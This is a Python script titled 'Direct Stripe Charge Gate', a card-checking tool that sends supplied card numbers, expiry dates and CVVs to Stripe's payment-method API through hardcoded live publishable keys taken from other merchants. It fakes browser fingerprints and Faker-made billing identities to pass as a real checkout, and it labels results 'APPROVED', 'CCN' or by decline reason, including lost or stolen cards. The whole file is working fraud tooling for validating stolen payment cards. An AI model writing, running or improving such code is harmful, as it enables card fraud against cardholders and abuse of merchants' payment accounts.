"""
Direct Stripe Charge Gate
Uses verified working PK keys to create Payment Methods directly
NO site scraping - goes straight to Stripe API
"""

import requests
import random
from typing import Tuple
from faker import Faker
from user_agent import generate_user_agent
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# Verified working Stripe PK keys (tested and confirmed to reach bank)
WORKING_PK_KEYS = [
    "pk_live_1TiySUjG2VvU27ZhnX775lWtq4Gq45tuRo3f47l3fel2t9TuG0hHT2dc9IuyITSCdm8scWA6aQ50qIPoPZ8DZuMns009QRfWOPT",
    "pk_live_h5ocNWNpicLCfBJvLialXsb900SaJnJscz",
    "pk_live_PIgfgtbeSSGEw3k9419FHnJE",
    "pk_live_517qVRFEBuKNYj3GGrfRFn4DTvNfHqNs8CSXnjmdgbQ9qlum98lytMIwwnDlFQ6QCpBP1OBn3rNGf4lNVfR2VqMa1002t2ZLBrn",
]


def _generate_stripe_ids() -> dict:
    def rand_hex(n):
        return ''.join(random.choice('0123456789abcdef') for _ in range(n))
    return {
        'guid': f"{rand_hex(8)}-{rand_hex(4)}-{rand_hex(4)}-{rand_hex(4)}-{rand_hex(12)}",
        'muid': f"{rand_hex(8)}-{rand_hex(4)}-{rand_hex(4)}-{rand_hex(4)}-{rand_hex(12)}",
        'sid': f"{rand_hex(8)}-{rand_hex(4)}-{rand_hex(4)}-{rand_hex(4)}-{rand_hex(12)}",
    }


def _create_payment_method(session: requests.Session, pk_key: str, ua: str,
                            card_num: str, card_mon: str, card_yer: str, card_cvc: str,
                            billing: dict) -> Tuple[str, bool]:
    """
    Create Stripe Payment Method - this contacts Stripe which verifies with the bank.
    Returns (result_message, is_live)
    """
    url = "https://api.stripe.com/v1/payment_methods"
    
    full_year = f"20{card_yer}" if len(card_yer) == 2 else card_yer
    ids = _generate_stripe_ids()
    
    data = {
        'type': 'card',
        'card[number]': card_num,
        'card[cvc]': card_cvc,
        'card[exp_month]': card_mon,
        'card[exp_year]': full_year,
        'billing_details[name]': billing['name'],
        'billing_details[email]': billing['email'],
        'billing_details[address][city]': billing['city'],
        'billing_details[address][country]': billing['country'],
        'billing_details[address][line1]': billing['address'],
        'billing_details[address][postal_code]': billing['zip'],
        'billing_details[address][state]': billing['state'],
        'guid': ids['guid'],
        'muid': ids['muid'],
        'sid': ids['sid'],
        'payment_user_agent': 'stripe.js/c74c4f2f9d; stripe-js-v3/c74c4f2f9d',
        'time_on_page': str(random.randint(30000, 90000)),
        'key': pk_key,
    }
    
    headers = {
        'User-Agent': ua,
        'Accept': 'application/json',
        'Content-Type': 'application/x-www-form-urlencoded',
        'Origin': 'https://js.stripe.com',
        'Referer': 'https://js.stripe.com/',
    }
    
    try:
        response = session.post(url, data=data, headers=headers, timeout=30, verify=False)
        result = response.json()
        
        if 'error' in result:
            error = result['error']
            code = error.get('code', '')
            message = error.get('message', '')
            decline_code = error.get('decline_code', '')
            
            # Bank responses - these mean the card reached the bank
            if code == 'incorrect_cvc' or 'cvc' in message.lower() or 'security code' in message.lower():
                return "CCN", True
            elif code == 'expired_card':
                return "DECLINED - Card Expired", True
            elif code == 'invalid_number' or 'invalid card number' in message.lower():
                return "DECLINED - Invalid Number", False
            elif code == 'card_declined':
                if decline_code == 'do_not_honor':
                    return "DECLINED - Do Not Honor", True
                elif decline_code == 'insufficient_funds':
                    return "DECLINED - Insufficient Funds", True
                elif decline_code in ('stolen_card', 'lost_card'):
                    return "DECLINED - Lost/Stolen Card", True
                elif decline_code == 'fraudulent':
                    return "DECLINED - Fraud", True
                elif decline_code == 'generic_decline':
                    return "DECLINED - Bank Declined", True
                elif decline_code:
                    return f"DECLINED - {decline_code}", True
                return "DECLINED - Card Declined", True
            elif 'rate limit' in message.lower():
                return "DECLINED - Rate Limited", False
            elif 'unsupported' in message.lower():
                return "DECLINED - Key Unsupported", False
            
            return f"DECLINED - {message[:35]}", False
        
        # Successful payment method creation
        if 'id' in result and result['id'].startswith('pm_'):
            card_info = result.get('card', {})
            brand = card_info.get('brand', 'unknown').upper()
            last4 = card_info.get('last4', '****')
            country = card_info.get('country', 'XX')
            
            checks = card_info.get('checks', {})
            cvc_check = checks.get('cvc_check', 'unknown')
            
            if cvc_check == 'pass':
                return f"APPROVED ✅ [{brand} ****{last4}] {country} CVV✓", True
            elif cvc_check == 'fail':
                return "CCN", True
            else:
                return f"APPROVED ✅ [{brand} ****{last4}] {country}", True
        
        return "DECLINED - No PM created", False
        
    except requests.exceptions.Timeout:
        return "DECLINED - Timeout", False
    except Exception as e:
        return f"DECLINED - {str(e)[:30]}", False


def check(card_num: str, card_mon: str, card_yer: str, card_cvc: str, amount: str = "dollar") -> str:
    """
    Direct Stripe check via Payment Method creation.
    This goes straight to Stripe API - no site scraping needed.
    The 'amount' parameter is for compatibility but PM creation is $0 auth.
    """
    if len(card_yer) == 4:
        card_yer = card_yer[2:]
    
    session = requests.Session()
    ua = generate_user_agent()
    fake = Faker()
    
    first_name = fake.first_name()
    last_name = fake.last_name()
    
    billing = {
        'name': f"{first_name} {last_name}",
        'email': f"{first_name.lower()}.{last_name.lower()}{random.randint(10, 99)}@gmail.com",
        'address': fake.street_address(),
        'city': fake.city(),
        'state': fake.state_abbr(),
        'zip': fake.zipcode(),
        'country': 'US',
    }
    
    # Try each working key until one succeeds or gives a definitive response
    for pk_key in WORKING_PK_KEYS:
        result, is_live = _create_payment_method(session, pk_key, ua, 
                                                  card_num, card_mon, card_yer, card_cvc,
                                                  billing)
        
        # If we got a real response (not key error), return it
        if is_live or 'unsupported' not in result.lower():
            return result
    
    return "DECLINED - All keys failed"


def check_cent(card_num: str, card_mon: str, card_yer: str, card_cvc: str) -> str:
    return check(card_num, card_mon, card_yer, card_cvc, "cent")


def check_fifty(card_num: str, card_mon: str, card_yer: str, card_cvc: str) -> str:
    return check(card_num, card_mon, card_yer, card_cvc, "fifty")


def check_dollar(card_num: str, card_mon: str, card_yer: str, card_cvc: str) -> str:
    return check(card_num, card_mon, card_yer, card_cvc, "dollar")


if __name__ == "__main__":
    import sys
    if len(sys.argv) >= 5:
        result = check(sys.argv[1], sys.argv[2], sys.argv[3], sys.argv[4])
        print(result)
    else:
        print("Usage: python stripe_direct_charge.py <card_num> <month> <year> <cvv>")
